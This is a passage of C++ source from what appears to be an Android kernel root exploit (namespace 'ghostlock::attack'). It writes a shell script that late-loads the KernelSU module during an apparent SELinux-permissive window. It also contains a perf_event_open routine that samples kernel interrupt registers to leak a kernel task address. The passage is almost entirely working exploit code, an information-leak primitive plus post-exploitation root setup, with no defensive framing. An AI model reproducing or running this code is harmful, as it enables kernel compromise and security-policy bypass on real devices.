            "  echo \"[*] late-load kmi=$KMI manager=$MANAGER restart=$RESTART_TARGET\" >>\"$LOG\"\n"
            /* --package-name is the manager app ksud restarts at the end of the
             * userspace stages; --kmi keeps the KMI detection ours. Pointing it at
             * the placeholder keeps our own process alive: the restart is there to
             * give the manager a fresh ksu fd, which our `:manager` process already
             * gets by being created after the load, while the force-stop it starts
             * with only succeeded in dropping the UI to the launcher (the follow-up
             * `am start` cannot reach the activity service from this domain —
             * `cmd: Can't find service: activity`, rc=20). */
            "  if [ -n \"$RESTART_TARGET\" ]; then\n"
            "    \"$KSUD\" late-load --kmi \"$KMI\" --package-name \"$RESTART_TARGET\" >>\"$LOG\" 2>&1\n"
            "  else\n"
            "    \"$KSUD\" late-load --kmi \"$KMI\" >>\"$LOG\" 2>&1\n"
            "  fi\n"
            "  LOAD_RC=$?\n"
            "  echo \"[*] late-load exit=$LOAD_RC\" >>\"$LOG\"\n"
            "  if [ \"$LOAD_RC\" -ne 0 ]; then\n"
            "    echo '[!] KernelSU module not loaded' >>\"$LOG\"\n"
            "    exit 1\n"
            "  fi\n"
            "else\n"
            "  echo '[!] ksud missing; cannot late-load' >>\"$LOG\"\n"
            "  exit 1\n"
            "fi\n"
            "echo '[+] KernelSU module loaded' >>\"$LOG\"\n"
            /* ksud's userspace stages run here; re-assert the identity in case
             * something along the way invalidated it (track_throne). */
            "set_manager_appid\n"
            "MOD_READY=no\n"
            "for i in $(seq 1 10); do\n"
            "  if [ -d /sys/module/kernelsu ] || grep -q kernelsu /proc/modules 2>/dev/null; then MOD_READY=yes; break; fi\n"
            "  sleep 0.1\n"
            "done\n"
            "MOD_SYSFS=no; [ -d /sys/module/kernelsu ] && MOD_SYSFS=yes\n"
            "MOD_LIST=no; if grep -q kernelsu /proc/modules 2>/dev/null; then MOD_LIST=yes; fi\n"
            "echo \"[*] module probe after load: ready=$MOD_READY sysfs=$MOD_SYSFS modules=$MOD_LIST\" >>\"$LOG\"\n"
            /* The manager's JNI bridge caches get_info/driver fd once per process, so
             * it must only be asked after the module exists. Recording the boot id we
             * loaded the module in lets the app decide without asking (and lets the
             * same process report correctly right after the run). */
            "if [ \"$MOD_READY\" = yes ]; then\n"
            "  BOOT_ID=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)\n"
            "  if [ -n \"$BOOT_ID\" ]; then\n"
            "    echo \"$BOOT_ID\" > \"$HOME_DIR/ksu-module-boot\"\n"
            "    chmod 644 \"$HOME_DIR/ksu-module-boot\" 2>/dev/null\n"
            "  fi\n"
            "  echo \"[*] module marker boot=$BOOT_ID\" >>\"$LOG\"\n"
            "fi\n"
            /* Full log snapshot: the dump ran before the load, so its copy holds
             * only the pre-load lines. Kept inside the permissive window because
             * /storage is not writable from this domain once enforcing is back. */
            "if [ -n \"$DEBUG_DIR\" ]; then cp \"$LOG\" \"$DEBUG_DIR/ksu.log\" 2>/dev/null; fi\n"
            "echo \"[*] script tail done\" >>\"$LOG\"\n",
            (config::runtime_config_snapshot().home_dir.c_str()),
            (config::runtime_config_snapshot().ksu_log_path.c_str()),
            (config::runtime_config_snapshot().ksud_path.c_str()),
            (config::runtime_config_snapshot().ksu_manager_package.c_str()),
            restart_target.c_str(),
            (config::runtime_config_snapshot().debug_dir.c_str()));
        if (n < 0 || n >= static_cast<int32_t>(script.size())) {
            pr_warning("root tail script too long\n");
            return;
        }
        if (write(sfd.get(), script.data(), static_cast<size_t>(n)) != n) {
            pr_warning("write root tail script failed errno=%d\n", errno);
        }
        sfd.reset();
        chmod(tail_path.c_str(), 0755);
        pr_info("root tail script written path=%s bytes=%d\n", tail_path.c_str(), n);
    }

    /* Find a task through perf sample records. */
    uintptr_t perf_find_task(void) {
        struct perf_event_attr pe{};
        pe.type = PERF_TYPE_SOFTWARE;
        pe.size = sizeof(pe);
        pe.config = PERF_COUNT_SW_CPU_CLOCK;
        pe.sample_period = 5000;
        pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
        pe.sample_regs_intr = (1ULL << 32) - 1;
        pe.disabled = 1;
        pe.exclude_user = 1;
        pe.exclude_hv = 1;
        pe.exclude_idle = 1;

        errno = 0;
        support::UniqueFd fd(static_cast<int32_t>(syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0)));
        if (!fd.valid()) {
            pr_warning("perf_event_open failed errno=%d\n", errno);
            return 0;
        }
        constexpr size_t kPerfPageSize = 4096;
        constexpr size_t kPerfDataPages = 32;
        constexpr size_t kPerfDataSize = kPerfPageSize * kPerfDataPages;
        const size_t msz = kPerfPageSize + kPerfDataSize;
        void *mapped = mmap(nullptr, msz, PROT_READ | PROT_WRITE, MAP_SHARED, fd.get(), 0);
        if (mapped == MAP_FAILED) {
            pr_warning("perf mmap failed errno=%d\n", errno);
            return 0;
        }
        /* Declaration order keeps the original release order: munmap (buf) runs
         * before close (fd) when this scope exits. */
        support::MappedRegion buf(mapped, msz);
        ioctl(fd.get(), PERF_EVENT_IOC_ENABLE, 0);
        for (int32_t i = 0; i < 500000; i++) syscall(__NR_getpid);
        ioctl(fd.get(), PERF_EVENT_IOC_DISABLE, 0);
        auto *hdr = static_cast<struct perf_event_mmap_page *>(buf.data());
        const uint64_t head = hdr->data_head;
        std::atomic_thread_fence(std::memory_order_acquire);
        char *base = reinterpret_cast<char *>(buf.data()) + kPerfPageSize;
        uint64_t pos = hdr->data_tail;
        std::array<uintptr_t, 256> cands{};
        int32_t nc = 0;
        while (pos < head && nc < static_cast<int32_t>(cands.size())) {
            auto *ev = reinterpret_cast<struct perf_event_header *>(
                base + (pos % kPerfDataSize));
            if (ev->size == 0) break;
            if (ev->type == PERF_RECORD_SAMPLE) {
                char *p = reinterpret_cast<char *>(ev) + sizeof(*ev);
                p += 8; /* skip IP */
                uint64_t abi = *reinterpret_cast<uint64_t *>(p);
                p += 8;
                if (abi == 1 || abi == 2) {
                    uint64_t *regs = reinterpret_cast<uint64_t *>(p);
                    for (int32_t i = 0; i < 32 && nc < static_cast<int32_t>(cands.size()); i++) {
                        uint64_t v = regs[i];
                        /* the tag nibble replaces bits 56-59; 0xf restores the canonical VA */
                        v |= 0x0fULL << 56;
                        if (in_direct_map(v))
                            cands[static_cast<size_t>(nc++)] = v;
                    }
                }
            }
            pos += ev->size;
        }
        hdr->data_tail = head;
        if (!nc) return 0;
        uintptr_t best = 0;
        int32_t best_cnt = 0;
        for (int32_t i = 0; i < nc; i++) {
            const auto at = cands[static_cast<size_t>(i)];
            const int32_t cnt = static_cast<int32_t>(
                std::count(cands.begin(), cands.begin() + nc, at));
            if (cnt > best_cnt) {
                best_cnt = cnt;
                best = at;
            }
        }
        pr_info("perf task: 0x%016zx (%d/%d votes)\n", best, best_cnt, nc);
        return best;
    }
} // namespace ghostlock::attack
